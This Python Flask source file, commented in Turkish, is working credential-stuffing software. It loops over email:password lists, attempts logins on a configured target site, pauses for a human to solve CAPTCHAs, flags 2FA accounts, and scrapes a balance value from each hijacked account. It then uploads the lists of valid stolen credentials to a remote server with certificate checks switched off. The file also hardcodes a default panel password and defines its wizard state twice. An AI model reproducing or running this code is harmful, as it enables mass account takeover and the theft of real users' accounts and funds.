    _tarama.update({"aktif": True, "durdur": False, "bekle": False, "tamamlanan": 0,
                    "basarili": 0, "hatali": 0, "bos": 0, "mevcut": "", "loglar": [],
                    "kadi": kadi})
    # auto_core'daki bekleme döngülerine event'i inject et
    try:
        import auto_core as ac_mod
        ac_mod._DUR_EVENT = _dur_event
    except Exception:
        pass
    t = threading.Thread(target=_tarama_calistir, daemon=True)
    t.start()
    return jsonify({"ok": True})

@app.route("/tarama/durdur", methods=["POST"])
def tarama_durdur():
    _tarama["durdur"] = True
    if _dur_event:
        _dur_event.set()
    return jsonify({"ok": True})

@app.route("/tarama/bekle", methods=["POST"])
def tarama_bekle():
    """Mevcut hesabi bitir, bir sonrakinde dur (pause)."""
    _tarama["bekle"] = True
    return jsonify({"ok": True})

@app.route("/tarama/devam", methods=["POST"])
def tarama_devam():
    """Duraklanan taramayi devam ettir."""
    _tarama["bekle"] = False
    return jsonify({"ok": True})

def _site_config_oku():
    """
    Kullanicinin kaydettigi site ayarlarini okur.
    Oncelik: Railway (aktif kullanici varsa), fallback: yerel cache
    """
    kadi = _aktif_kadi_al()
    if kadi:
        cfg = _railway_site_config_oku(kadi)
        if cfg:
            return cfg
    # Fallback: yerel
    p = DATA_DIR() / "site_config.json"
    if not p.exists():
        return {}
    try:
        return json.loads(p.read_text(encoding="utf-8"))
    except:
        return {}


def _tarayici_kapali_mi(page):
    """Tarayicinin kapanip kapanmadigini kontrol eder."""
    if page is None:
        return True
    try:
        _ = page.url
        _ = page.title  # Ek kontrol
        return False
    except Exception:
        return True

def _tarama_klasoru_olustur(login_url=""):
    """
    DATA_DIR / taramalar / kullanici_adi / site_tam_adi/
    Ayni klasor zaten varsa uzerine yazar (devam eder).
    Site adini login_url'den tam olarak ceker: https://www.scopehosts.com/login -> scopehosts.com
    """
    kadi = _tarama.get("kadi", "anonim") or "anonim"

    site_adi = "tarama"
    if login_url:
        try:
            from urllib.parse import urlparse
            parsed = urlparse(login_url)
            netloc = parsed.netloc.lower()
            # www. onekini kaldir
            if netloc.startswith("www."):
                netloc = netloc[4:]
            # Gecersiz karakter temizle (dosya adi icin)
            site_adi = re.sub(r"[^a-zA-Z0-9._-]", "_", netloc) or "tarama"
        except Exception:
            site_adi = "tarama"

    klasor = DATA_DIR() / "taramalar" / kadi / site_adi
    klasor.mkdir(parents=True, exist_ok=True)
    return klasor


def _tarama_calistir():
    try:
        kadi_tarama = _aktif_kadi_al() or _tarama.get("kadi", "anonim")
        # Hesapları Railway'den çek
        hesap_icerik = _railway_hesaplar_oku(kadi_tarama)
        if not hesap_icerik.strip():
            # Fallback: yerel
            p = HESAPLAR()
            hesap_icerik = p.read_text(encoding="utf-8") if p.exists() else ""
        if not hesap_icerik.strip():
            log("hesaplar.txt bulunamadı veya boş!", "hata"); _tarama["aktif"] = False; return

        hesaplar = [(l.split(":", 1)[0].strip(), l.split(":", 1)[1].strip())
                    for l in hesap_icerik.splitlines()
                    if ":" in l and l.strip() and not l.startswith("#")]

        _tarama["toplam"] = len(hesaplar)
        log(f"{len(hesaplar)} hesap yüklendi.", "ok")

        cfg        = _site_config_oku()
        login_url  = cfg.get("login_url", "").strip()
        logout_url = cfg.get("logout_url", "").strip()
        hatali_kw  = cfg.get("hatali_kw", "incorrect=true").strip() or "incorrect=true"
        stat_sel   = cfg.get("stat_selector", ".stat").strip() or ".stat"
        stat_url_1 = cfg.get("stat_url_1", "").strip()
        stat_url   = cfg.get("stat_url", "").strip()
        stat_min_s = cfg.get("stat_min", "").strip()
        login_btn  = cfg.get("login_btn", "").strip()
        captcha_var   = cfg.get("captcha_var", False)
        twofa_kontrol = cfg.get("twofa_kontrol", True)
        user_field    = cfg.get("user_field", "").strip()
        pass_field    = cfg.get("pass_field", "").strip()
        # stat minimum esigi
        try:
            stat_min = float(stat_min_s) if stat_min_s else None
        except ValueError:
            stat_min = None

        # Tarama klasorunu olustur (DATA_DIR/taramalar/kullanici/site/)
        tarama_dir = _tarama_klasoru_olustur(login_url)
        # Klasor yolunu sadece log.txt'ye yaz, kullanici arayuzune gosterme

        # Klasor icindeki sonuc dosyalari
        log_basarili = open(tarama_dir / "basarili.txt", "w", encoding="utf-8")
        log_hatali   = open(tarama_dir / "hatali.txt",   "w", encoding="utf-8")
        log_bos      = open(tarama_dir / "bos.txt",      "w", encoding="utf-8")
        log_genel    = open(tarama_dir / "log.txt",      "w", encoding="utf-8")

        # Railway'deki önceki sonuçları temizle (yeni tarama başlıyor)
        _railway_sonuc_temizle(["basarili", "hatali", "bos"], kadi_tarama)

        def _r_basarili(satir: str):
            """Başarılı sonucu hem yerel hem Railway'e yaz (arka plan thread)."""
            log_basarili.write(satir + "\n"); log_basarili.flush()
            threading.Thread(target=_railway_sonuc_ekle, args=("basarili", satir, kadi_tarama), daemon=True).start()

        def _r_hatali(satir: str):
            log_hatali.write(satir + "\n"); log_hatali.flush()
            threading.Thread(target=_railway_sonuc_ekle, args=("hatali", satir, kadi_tarama), daemon=True).start()

        def _r_bos(satir: str):
            log_bos.write(satir + "\n"); log_bos.flush()
            threading.Thread(target=_railway_sonuc_ekle, args=("bos", satir, kadi_tarama), daemon=True).start()

        def tlog(msg):
            """Hem ana loga hem de tarama klasoru log.txt'ye yaz."""
            if msg == "":
                log_genel.write("\n")
            else:
                log_genel.write(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}\n")
            log_genel.flush()

        # Klasor yolunu sadece log.txt'ye kaydet
        tlog(f"Tarama klasörü: {tarama_dir}")

        if not login_url:
            log("Site ayarları eksik! Hesaplar sekmesindeki 'Site Ayarları' bölümünü doldurun.", "hata")
            _tarama["aktif"] = False; return

        if not logout_url:
            from urllib.parse import urlparse
            parsed     = urlparse(login_url)
            logout_url = f"{parsed.scheme}://{parsed.netloc}/logout.php"

        log(f"Hedef: {login_url}", "info")
        log(f"Stat seçici: {stat_sel}", "info")

        sys.path.insert(0, str(EXE_DIR()))
        import auto_core as ac

        page = None
        try:
            page = ac.driver_ac()
            log("Tarayici acildi.", "ok")
        except Exception as e:
            log(f"Tarayici acilamadi: {e}", "hata")
            _tarama["aktif"] = False; return

        # Login sayfasini ac, form gorunene kadar bekle (CAPTCHA varsa kullanici gececek)
        try:
            log("Login sayfasina gidiliyor...", "info")
            page.get(login_url)
            page.wait.doc_loaded()
            time.sleep(1)

            # Username input gorununce devam et
            # Gorununmuyorsa CAPTCHA veya baska engel var demek — kullaniciya bildir
            user_field_cfg = cfg.get("user_field", "").strip()
            form_hazir = ac.login_formu_hazir_mi(page, user_field_cfg)
            if not form_hazir:
                log("[!] Login formu henuz gorunmuyor (CAPTCHA olabilir).", "uyari")
                log(">>> Tarayicida engeli gecerek login formuna ulasin.", "uyari")
                log(">>> Form gorunur olmaya baslaninca tarama otomatik devam edecek (max 2 dk).", "uyari")
                _tarama["cloudflare"] = True
                gecti = ac.login_formu_bekle(page, user_field=user_field_cfg, max_sn=120)
                _tarama["cloudflare"] = False
                if gecti:
                    log("[OK] Login formu gorundu, tarama basliyor...", "ok")
                else:
                    log("[X] 2 dakikada login formuna ulasilamadi, tarama durduruluyor.", "hata")
                    _tarama["aktif"] = False; return
            else:
                log("Login formu hazir, tarama basliyor...", "ok")
        except Exception as e:
            log(f"Sayfa acma hatasi: {e}", "hata")

        for i, (email, sifre) in enumerate(hesaplar):
            # --- DURDUR kontrolu ---
            if _tarama["durdur"]:
                msg = " Tarama bitirildi."; log(msg, "uyari"); tlog(msg); break

            # --- BEKLE (pause) kontrolu ---
            while _tarama["bekle"] and not _tarama["durdur"]:
                time.sleep(0.5)
            if _tarama["durdur"]:
                msg = " Tarama bitirildi."; log(msg, "uyari"); tlog(msg); break

            # --- TARAYICI KAPALI KONTROL ---
            if _tarayici_kapali_mi(page):
                msg = "[!] Tarayıcınız kapanmıştır, tarama bitirilmiştir."
                log(msg, "hata"); tlog(msg)
                _tarama["durdur"] = True
                break

            _tarama["mevcut"]     = email
            _tarama["tamamlanan"] = i + 1
            satir = f"[{i+1}/{len(hesaplar)}] {email}"
            log(satir, "info"); tlog(satir)

            if not ac.email_gecerli_mi(email):
                kayit = f"{email}:{sifre} | email formati degil"
                _r_hatali(kayit)
                _tarama["hatali"] += 1
                msg = f"[X] Gecersiz email formati -> {email}"
                log(msg, "hata"); tlog(msg)
                log("", "info"); tlog("")
                continue

            try:
                durum, url = ac.giris_dene(page, email, sifre, login_url, hatali_kw, captcha_var, user_field, pass_field, login_btn)
            except Exception as e:
                if _tarayici_kapali_mi(page):
                    msg = "[!] Tarayıcınız kapanmıştır, tarama bitirilmiştir."
                    log(msg, "hata"); tlog(msg)
                    _tarama["durdur"] = True
                    break
                msg = f"Hata: {e}"; log(msg, "hata"); tlog(msg)
                durum = "HATALI"

            # --- CAPTCHA çıktıysa sonsuz bekle (giris_dene tespit etti) ---
            if durum == "CAPTCHA":
                msg = f"[⏸] CAPTCHA algılandı ({email}) — tarayıcıda çözün, tarama bekliyor..."
                log(msg, "uyari"); tlog(msg)
                _tarama["cloudflare"] = True
                while not _tarama["durdur"]:
                    gecti = ac.login_formu_bekle(page, user_field=user_field, max_sn=60)
                    if gecti:
                        break
                    if _tarama["durdur"]:
                        break
                    msg2 = "[⏸] Hâlâ CAPTCHA bekleniyor, çözene kadar tarama duraklatıldı..."
                    log(msg2, "uyari"); tlog(msg2)
                _tarama["cloudflare"] = False
                if _tarama["durdur"]:
                    msg = "[X] Kullanıcı taramayı durdurdu (CAPTCHA beklenirken)."
                    log(msg, "hata"); tlog(msg)
                    break
                log("[OK] CAPTCHA geçildi, bu hesap tekrar deneniyor...", "ok"); tlog("[OK] CAPTCHA geçildi")
                # CAPTCHA geçildi, aynı hesabı tekrar dene
                try:
                    durum, url = ac.giris_dene(page, email, sifre, login_url, hatali_kw, captcha_var, user_field, pass_field, login_btn)
                except Exception as e2:
                    msg = f"Hata (CAPTCHA sonrası): {e2}"; log(msg, "hata"); tlog(msg)
                    durum = "HATALI"

            if durum == "BASARILI":
                # 2FA kaynak kodu kontrolu
                if twofa_kontrol:
                    try:
                        kaynak = page.html.lower()
                        twofa_kelimeler = [
                            "two-factor", "two factor", "2fa", "twofactor",
                            "authenticator", "verification code", "otp", "one-time",
                            "çift doğrulama", "iki adım", "doğrulama kodu"
                        ]
                        if any(k in kaynak for k in twofa_kelimeler):
                            durum = "2FA"
                    except Exception:
                        pass

            if durum == "BASARILI":
                # -- STAT OKUMA (yeni akis) ------------------------------
                try:
                    stat, stat_kaynak = ac.stat_oku_sayfadan(page, stat_sel, stat_url_1, stat_url)
                except Exception:
                    stat, stat_kaynak = "-", "hata"
                if stat_kaynak != "anasayfa" and stat_kaynak != "bulunamadi":
                    msg = f"  -> Stat bulundu ({stat_kaynak}): {stat}"
                    log(msg, "info"); tlog(msg)

                # Hala yoksa hataliya dusur
                if not stat or stat.strip() in ("-", "", "None"):
                    kayit = f"{email}:{sifre} | stat değeri yok"
                    _r_hatali(kayit)
                    _tarama["hatali"] += 1
                    msg = f"[X] Stat değeri yok -> {email}"
                    log(msg, "hata"); tlog(msg)
                    log("", "info"); tlog("")
                    try: ac.cikis_yap(page, login_url, logout_url)
                    except: pass
                else:
                    kayit = f"{email}:{sifre} | stat={stat}"
                    try:    stat_sayi = float(str(stat).strip().replace(",", "."))
                    except: stat_sayi = 1.0
                    # stat_min kontrolu: esik tanimlandiysa altindakiler "bos" sayilir
                    if stat_min is not None:
                        is_bos = stat_sayi < stat_min
                    else:
                        is_bos = stat_sayi == 0
                    if is_bos:
                        _r_bos(kayit)
                        _tarama["bos"] += 1
                        msg = f"[v] Başarılı (boş/min altı) -> {email} | stat={stat}"
                        log(msg, "uyari"); tlog(msg)
                    else:
                        _r_basarili(kayit)
                        _tarama["basarili"] += 1
                        msg = f"[v] Başarılı -> {email} | stat={stat}"
                        log(msg, "ok"); tlog(msg)
                    log("", "info"); tlog("")
                    try: ac.cikis_yap(page, login_url, logout_url)
                    except: pass
            elif durum == "HATALI":
                kayit = f"{email}:{sifre}"
                _r_hatali(kayit)
                _tarama["hatali"] += 1
                msg = f"[X] Hatalı -> {email}"; log(msg, "hata"); tlog(msg)
                log("", "info"); tlog("")
            elif durum == "2FA":
                kayit = f"{email}:{sifre} | 2FA"
                _r_hatali(kayit)
                _tarama["hatali"] += 1
                msg = f"2FA -> {email}"; log(msg, "uyari"); tlog(msg)
                log("", "info"); tlog("")
                try: page.quit()
                except: pass
                try: page = ac.driver_ac()
                except: pass
            else:
                kayit = f"{email}:{sifre} | belirsiz"
                _r_hatali(kayit)
                _tarama["hatali"] += 1
                msg = f"[X] Belirsiz sonuç -> {email}"; log(msg, "hata"); tlog(msg)
                log("", "info"); tlog("")

        try: page.quit()
        except: pass
        ozet = f"Tamamlandı! Başarılı:{_tarama['basarili']} Hatalı:{_tarama['hatali']} Boş:{_tarama['bos']}"
        log(ozet, "ok"); tlog(ozet)

        # Ozet dosyasi
        try:
            (tarama_dir / "ozet.txt").write_text(
                f"Kullanıcı : {_tarama.get('kadi','?')}\n"
                f"Tarih     : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
                f"Toplam    : {_tarama['toplam']}\n"
                f"Başarılı  : {_tarama['basarili']}\n"
                f"Hatalı    : {_tarama['hatali']}\n"
                f"Boş       : {_tarama['bos']}\n"
                f"Hedef     : {login_url}\n",
                encoding="utf-8"
            )
        except Exception: pass

        # Tarama ozetini Railway'e gonder (basarili + hatali + bos txt ile birlikte)
        try:
            import urllib.request, ssl
            ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
            url_hc, secret_hc = _hc_url_oku()
            if url_hc:
                tarih_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

                # Her txt'in basina site ve tarih bilgisi ekle
                def txt_oku_ve_hazirla(dosya_yolu, baslik):
                    try:
                        icerik = dosya_yolu.read_text(encoding="utf-8").strip() if dosya_yolu.exists() else ""
                    except Exception:
                        icerik = ""
                    if not icerik:
                        return ""
                    header = (
                        f"# {baslik}\n"
                        f"# Site     : {login_url}\n"
                        f"# Tarih    : {tarih_str}\n"
                        f"# Kullanıcı: {_tarama.get('kadi', '?')}\n"
                        f"# Toplam   : {_tarama['toplam']} | "
                        f"Başarılı: {_tarama['basarili']} | "
                        f"Hatalı: {_tarama['hatali']} | "
                        f"Boş: {_tarama['bos']}\n"
                        f"{'-' * 60}\n"
                    )
                    return header + icerik

                # Site adini login_url'den cikar (klasor adi icin)
                try:
                    from urllib.parse import urlparse
                    _p = urlparse(login_url)
                    site_adi = _p.netloc.lower().replace("www.", "")
                    site_adi = re.sub(r"[^a-zA-Z0-9._-]", "_", site_adi) or "tarama"
                except Exception:
                    site_adi = "tarama"

                basarili_icerik = txt_oku_ve_hazirla(tarama_dir / "basarili.txt", "BAŞARILI HESAPLAR")
                hatali_icerik   = txt_oku_ve_hazirla(tarama_dir / "hatali.txt",   "HATALI HESAPLAR")
                bos_icerik      = txt_oku_ve_hazirla(tarama_dir / "bos.txt",      "BOŞ HESAPLAR")

                payload = json.dumps({
                    "mac"        : mac_al(),
                    "kadi"       : _tarama.get("kadi", "?"),
                    "hedef"      : login_url,
                    "site_adi"   : site_adi,
                    "tarih"      : tarih_str,
                    "toplam"     : _tarama["toplam"],
                    "basarili"   : _tarama["basarili"],
                    "hatali"     : _tarama["hatali"],
                    "bos"        : _tarama["bos"],
                    "basarili_txt": basarili_icerik[-80000:],
                    "hatali_txt" : hatali_icerik[-80000:],
                    "bos_txt"    : bos_icerik[-40000:],
                }, ensure_ascii=False).encode("utf-8")

                req = urllib.request.Request(
                    f"{url_hc}/tarama/sonuc",
                    data=payload,
                    headers={"Content-Type": "application/json", "X-HC-Secret": secret_hc},
                    method="POST"
                )
                urllib.request.urlopen(req, timeout=30, context=ctx)
                log(" Tarama sonuçları Railway'e gönderildi.", "ok")
        except Exception as e:
            log(f"[!] Tarama gönderilemedi: {e}", "uyari")

        try: log_basarili.close()
        except: pass
        try: log_hatali.close()
        except: pass
        try: log_bos.close()
        except: pass
        try: log_genel.close()
        except: pass
    except Exception as e:
        log(f"Kritik hata: {e}", "hata")
    finally:
        _tarama["aktif"]  = False
        _tarama["durdur"] = False
        _tarama["bekle"]  = False
        _tarama["mevcut"] = ""


# ======================================
#  PANEL SIFRESI
# ======================================
PANEL_SIFRE_FILE = lambda: DATA_DIR() / "panel_sifre.txt"
PANEL_SIFRE_DEFAULT = "Admin123*"

def panel_sifre_oku():
    p = PANEL_SIFRE_FILE()
    if p.exists():
        try: return p.read_text(encoding="utf-8").strip()
        except: pass
    return PANEL_SIFRE_DEFAULT

@app.route("/panel-sifre/dogrula", methods=["POST"])
def panel_sifre_dogrula():
    girilen = (request.json or {}).get("sifre", "")
    return jsonify({"ok": girilen == panel_sifre_oku()})

@app.route("/panel-sifre/degistir", methods=["POST"])
def panel_sifre_degistir():
    yeni = (request.json or {}).get("sifre", "").strip()
    if len(yeni) < 4:
        return jsonify({"ok": False, "hata": "Şifre en az 4 karakter olmalı."})
    PANEL_SIFRE_FILE().write_text(yeni, encoding="utf-8")
    return jsonify({"ok": True})

# ======================================
#  WIZARD - REHBERLI KURULUM
# ======================================
_wizard = {
    "aktif": False,
    "page": None,          # DrissionPage instance
    "adim": 0,             # 0=bekliyor, 1=site açık, 2=giris_izleniyor, 3=login_tamam, 4=stat_seciliyor, 5=bitti
    "kayit": {
        "login_url": "",
        "logout_url": "",
        "user_field": "",
        "pass_field": "",
        "login_btn": "",
        "hatali_kw": "incorrect=true",
        "stat_selector": "",
        "stat_url": "",
        "stat_url_1": "",
        "stat_min": "",
        "captcha_var": False,
        "twofa_kontrol": True,
    },
    "log": [],
    "mevcut_url": "",
    "stat_ornekler": [],
    # Onay sistemi
    "soru": None,          # {"tip": "login_url"|"user_field"|"pass_field", "deger": "...", "secenekler": [...]} veya None
    "soru_bekleniyor": False,  # True iken izleme thread'i bekler
    "soru_cevap": None,    # "evet"|"hayir"|seçilen değer
}

def _wlog(msg):
    _wizard["log"].append({"t": time.strftime("%H:%M:%S"), "m": msg})
    if len(_wizard["log"]) > 100:
        _wizard["log"] = _wizard["log"][-100:]


# ======================================
#  WIZARD --- REHBERLI KURULUM
# ======================================
_wizard = {
    "aktif": False,
    "page": None,
    "adim": 0,
    "kayit": {
        "login_url": "",
        "logout_url": "",
        "user_field": "",
        "pass_field": "",
        "login_btn": "",
        "hatali_kw": "incorrect=true",
        "stat_selector": "",
        "stat_url": "",
        "stat_url_1": "",
        "stat_min": "",
        "captcha_var": False,
        "twofa_kontrol": True,
    },
    "log": [],
    "mevcut_url": "",
    "stat_ornekler": [],
    "soru": None,
    "soru_bekleniyor": False,
    "soru_cevap": None,
    "stat_soruldu": False,
}


def _wlog(msg):
    _wizard["log"].append({"t": time.strftime("%H:%M:%S"), "m": msg})
    if len(_wizard["log"]) > 100:
        _wizard["log"] = _wizard["log"][-100:]


def _wizard_sor(tip, deger, secenekler=None, ipucu="", manuel=False, atlanabilir=False):
    _wizard["soru"] = {
        "tip": tip,
        "deger": deger,
        "secenekler": secenekler or [],
        "ipucu": ipucu,
        "manuel": manuel,
        "atlanabilir": atlanabilir,
    }
    _wizard["soru_bekleniyor"] = True
    _wizard["soru_cevap"] = None
    for _ in range(240):
        if not _wizard["aktif"]:
            break
        if _wizard["soru_cevap"] is not None:
            break
        time.sleep(1)
    cevap = _wizard["soru_cevap"]
    _wizard["soru"] = None
    _wizard["soru_bekleniyor"] = False
    _wizard["soru_cevap"] = None
    return cevap


def _wizard_url_al(page):
    try:
        url = page.url
        if url and url not in ("about:blank", "data:,", ""):
            return url
    except Exception:
        pass
    return None


def _wizard_izle():
    import sys
    sys.path.insert(0, str(EXE_DIR()))

    page = _wizard["page"]
    onceki_url = None
    login_url_kaydedildi = None
    form_taranmis = False
    stat_bekleme_basladi = None
    stat_soruldu_bu_sayfa = False

    _wlog("Tarayici izleniyor --- giris sayfasina gidin...")

    _dbg = EXE_DIR() / "wizard_debug.txt"

    def _dbg_yaz(msg):
        try:
            with open(_dbg, "a", encoding="utf-8") as f:
                f.write("[" + time.strftime("%H:%M:%S") + "] " + str(msg) + "\n")
        except Exception:
            pass

    _dbg_yaz("=== WIZARD BASLADI ===")

    while _wizard["aktif"]:
        try:
            mevcut = _wizard_url_al(page)
            _dbg_yaz("adim=" + str(_wizard["adim"]) + " mevcut=" + str(mevcut) + " onceki=" + str(onceki_url))

            if mevcut:
                _wizard["mevcut_url"] = mevcut

            adim = _wizard["adim"]

            if _wizard["soru_bekleniyor"]:
                time.sleep(0.5)
                continue

            # ADIM 1: URL bekleniyor
            if adim == 1:
                if mevcut and mevcut != onceki_url:
                    skip = ("edge://", "about:", "data:", "chrome://", "ntp.msn.com", "https://ntp.")
                    if any(mevcut.startswith(p) or p in mevcut for p in skip):
                        onceki_url = mevcut
                        time.sleep(1)
                        continue

                    _wlog("URL algilandi: " + mevcut)
                    cevap = _wizard_sor("login_url", mevcut, ipucu="Bu login sayfasi mi?")
                    if cevap == "evet":
                        _wizard["kayit"]["login_url"] = mevcut
                        login_url_kaydedildi = mevcut
                        form_taranmis = False
                        _wizard["adim"] = 2
                        _wlog("[OK] Login URL kaydedildi: " + mevcut)
                    elif cevap == "hayir":
                        cevap2 = _wizard_sor("manuel_giris", "",
                                             ipucu="Login URL'yi elle girin",
                                             manuel=True)
                        if cevap2 and cevap2.strip() and cevap2 != "__atla__":
                            _wizard["kayit"]["login_url"] = cevap2.strip()
                            login_url_kaydedildi = cevap2.strip()
                            form_taranmis = False
                            _wizard["adim"] = 2
                            _wlog("[OK] Login URL manuel: " + cevap2.strip())
                        else:
                            onceki_url = mevcut

            # ADIM 2: Login sayfasi --- form tara, login bekle
            elif adim == 2:
                if mevcut and mevcut != onceki_url and mevcut not in ("about:blank", "data:,"):
                    if (login_url_kaydedildi and onceki_url and
                            onceki_url.rstrip("/") == login_url_kaydedildi.rstrip("/")):
                        _wizard["kayit"]["stat_url_1"] = mevcut
                        stat_bekleme_basladi = time.time()
                        stat_soruldu_bu_sayfa = False
                        _wizard["adim"] = 3
                        _wlog("Giris algilandi -> " + mevcut)
                        _wlog("3 sn icinde stat class girebilirsiniz...")
                    else:
                        _wizard["kayit"]["login_url"] = mevcut
                        login_url_kaydedildi = mevcut
                        form_taranmis = False
                        _wlog("Login sayfasi degisti: " + mevcut)

                if not form_taranmis and mevcut:
                    _wizard_form_tara_onay(page)
                    form_taranmis = True

            # ADIM 3: Login sonrasi --- stat class veya yeni URL
            elif adim == 3:
                if (stat_bekleme_basladi and
                        time.time() - stat_bekleme_basladi >= 3 and
                        not stat_soruldu_bu_sayfa and
                        not _wizard["soru_bekleniyor"]):
                    stat_soruldu_bu_sayfa = True
                    _wlog("Stat class girin veya atlayin:")
                    cevap = _wizard_sor("stat_class", "",
                                        ipucu="CSS class/id girin (ornek: .balance veya #total)",
                                        manuel=True, atlanabilir=True)
                    if cevap and cevap.strip() and cevap != "__atla__":
                        _wizard["kayit"]["stat_selector"] = cevap.strip()
                        _wlog("[OK] Stat class: " + cevap.strip())
                    else:
                        _wlog("Stat class atlandi veya girilmedi.")
                    # Stat girilse de atlansa da adim 4'e gec (logout bekle)
                    _wizard["adim"] = 4
                    _wlog("Simdi siteden cikis yapin (logout)...")

                if mevcut and mevcut != onceki_url and mevcut not in ("about:blank", "data:,"):
                    if any(k in mevcut.lower() for k in ("logout", "signout", "sign-out", "log-out", "cikis")):
                        _wizard_logout_sor(mevcut)
                    else:
                        _wizard["kayit"]["stat_url"] = mevcut
                        stat_bekleme_basladi = time.time()
                        stat_soruldu_bu_sayfa = False
                        _wlog("Yeni sayfa: " + mevcut)

            # ADIM 4: Logout bekleniyor
            elif adim == 4:
                if mevcut and mevcut != onceki_url and not _wizard["soru_bekleniyor"]:
                    # Logout URL'yi bir kez sor
                    try:
                        from urllib.parse import urlparse
                        parsed = urlparse(mevcut)
                        varsayim = parsed.scheme + "://" + parsed.netloc + "/logout.php"
                    except Exception:
                        varsayim = mevcut
                    # Logout keyword varsa direkt sor, yoksa varsayimla sor
                    if any(k in mevcut.lower() for k in ("logout", "signout", "sign-out", "log-out", "cikis")):
                        _wizard_logout_sor(mevcut)
                    else:
                        _wizard_logout_sor(mevcut, varsayim=varsayim)
                    # Soru soruldu, onceki_url'yi guncelle ki tekrar sormasin
                    onceki_url = mevcut

            elif adim >= 5:
                break

            if mevcut:
                onceki_url = mevcut

        except Exception as e:
            _dbg_yaz("HATA: " + str(e))
            _wlog("Izleme hatasi: " + str(e))

        time.sleep(1)

    _dbg_yaz("=== WIZARD BITTI ===")
    _wlog("Izleme tamamlandi.")


def _wizard_logout_sor(mevcut, varsayim=None):
    gosterilen = varsayim or mevcut
    _wlog("Logout URL algilandi: " + gosterilen)
    cevap = _wizard_sor("logout_url", gosterilen, ipucu="Logout URL bu mu?")
    if cevap == "evet":
        _wizard["kayit"]["logout_url"] = gosterilen
        _wlog("[OK] Logout URL kaydedildi: " + gosterilen)
        _wizard["adim"] = 5
    elif cevap == "hayir":
        cevap2 = _wizard_sor("manuel_giris", "",
                             ipucu="Logout URL'yi elle girin",
                             manuel=True)
        if cevap2 and cevap2.strip() and cevap2 != "__atla__":
            _wizard["kayit"]["logout_url"] = cevap2.strip()
            _wlog("[OK] Logout URL manuel: " + cevap2.strip())
        _wizard["adim"] = 5


def _wizard_form_tara_onay(page, onay=True):
    try:
        import sys
        sys.path.insert(0, str(EXE_DIR()))
        import auto_core as ac

        try:
            page.wait.doc_loaded(timeout=5)
        except Exception:
            pass
        time.sleep(0.5)

        # Kullanici adi alani
        el_user = ac._kullanici_alani_bul(page)
        if el_user:
            name = (el_user.attr("name") or el_user.attr("id") or
                    el_user.attr("data-testid") or "").strip()
            if name:
                _wlog("Kullanici adi alani bulundu: " + name)
                cevap = _wizard_sor("user_field", name, ipucu="Kullanici adi alani bu mu?")
                if cevap == "evet":
                    _wizard["kayit"]["user_field"] = name
                    _wlog("[OK] Kullanici alani kaydedildi: " + name)
                elif cevap == "hayir":
                    c2 = _wizard_sor("manuel_giris", "",
                                     ipucu="Kullanici adi field name/id girin",
                                     manuel=True)
                    if c2 and c2.strip() and c2 != "__atla__":
                        _wizard["kayit"]["user_field"] = c2.strip()
                        _wlog("[OK] Kullanici alani manuel: " + c2.strip())

        # Sifre alani
        el_pass = ac._sifre_alani_bul(page)
        if el_pass:
            name = (el_pass.attr("name") or el_pass.attr("id") or "").strip()
            if name:
                _wlog("Sifre alani bulundu: " + name)
                cevap = _wizard_sor("pass_field", name, ipucu="Sifre alani bu mu?")
                if cevap == "evet":
                    _wizard["kayit"]["pass_field"] = name
                    _wlog("[OK] Sifre alani kaydedildi: " + name)
                elif cevap == "hayir":
                    c2 = _wizard_sor("manuel_giris", "",
                                     ipucu="Sifre field name/id girin",
                                     manuel=True)
                    if c2 and c2.strip() and c2 != "__atla__":
                        _wizard["kayit"]["pass_field"] = c2.strip()
                        _wlog("[OK] Sifre alani manuel: " + c2.strip())

        # Login butonu
        btn_name = ""
        for sel in ["css:button[type='submit']", "css:input[type='submit']",
                    "css:button[id*='login']", "css:button[class*='login']",
                    "css:button[class*='submit']"]:
            try:
                el = page.ele(sel, timeout=1)
                if el:
                    bn = (el.attr("id") or el.attr("name") or
                          ((el.attr("class") or "").split()[0] if el.attr("class") else "")).strip()
                    if bn:
                        btn_name = bn
                        break
            except Exception:
                pass

        if btn_name:
            _wlog("Login butonu bulundu: " + btn_name)
            cevap = _wizard_sor("login_btn", btn_name, ipucu="Login butonu bu mu?")
            if cevap == "evet":
                _wizard["kayit"]["login_btn"] = btn_name
                _wlog("[OK] Login butonu kaydedildi: " + btn_name)
            elif cevap == "hayir":
                c2 = _wizard_sor("manuel_giris", "",
                                 ipucu="Login butonu id/class girin (bos = siz tiklayin)",
                                 manuel=True, atlanabilir=True)
                if c2 and c2.strip() and c2 != "__atla__":
                    _wizard["kayit"]["login_btn"] = c2.strip()
                    _wlog("[OK] Login butonu manuel: " + c2.strip())
                else:
                    _wlog("Login butonuna siz tiklayacaksiniz.")
        else:
            _wlog("Login butonu otomatik bulunamadi.")
            c2 = _wizard_sor("login_btn_yok", "",
                             ipucu="Login butonu id/class girin veya bos birakin (siz tiklayin)",
                             manuel=True, atlanabilir=True)
            if c2 and c2.strip() and c2 != "__atla__":
                _wizard["kayit"]["login_btn"] = c2.strip()
                _wlog("[OK] Login butonu manuel: " + c2.strip())
            else:
                _wlog("Login butonuna siz tiklayacaksiniz.")

    except Exception as e:
        _wlog("Form tara hatasi: " + str(e))


def _wizard_form_tara(page):
    _wizard_form_tara_onay(page)


def _wizard_stat_tara(page):
    import re as _re
    try:
        time.sleep(1)
        ornekler = []
        gorulen = set()
        candidates = page.eles("css:span,div,td,p,strong,b,h1,h2,h3", timeout=4)
        for el in candidates[:300]:
            try:
                txt = (el.text or "").strip()
                if not txt or len(txt) > 60:
                    continue
                if not _re.search(r"\d", txt):
                    continue
                try:
                    ic = el.inner_html or ""
                    if "<" in ic and len(ic) > len(txt) + 5:
                        continue
                except Exception:
                    pass
                eid = (el.attr("id") or "").strip()
                cls = (el.attr("class") or "").strip()
                sel = ""
                if eid:
                    sel = "#" + eid
                elif cls:
                    parts = [c for c in cls.split() if len(c) > 2 and not c.startswith("col-")]
                    if parts:
                        sel = "." + parts[0]
                if sel and sel not in gorulen:
                    gorulen.add(sel)
                    ornekler.append({"sel": sel, "deger": txt[:40]})
                if len(ornekler) >= 20:
                    break
            except Exception:
                continue
        _wizard["stat_ornekler"] = ornekler
        if ornekler:
            _wlog(str(len(ornekler)) + " stat adayi bulundu.")
    except Exception as e:
        _wlog("Stat tara hatasi: " + str(e))


@app.route("/wizard/baslat", methods=["POST"])
def wizard_baslat():
    global _wizard
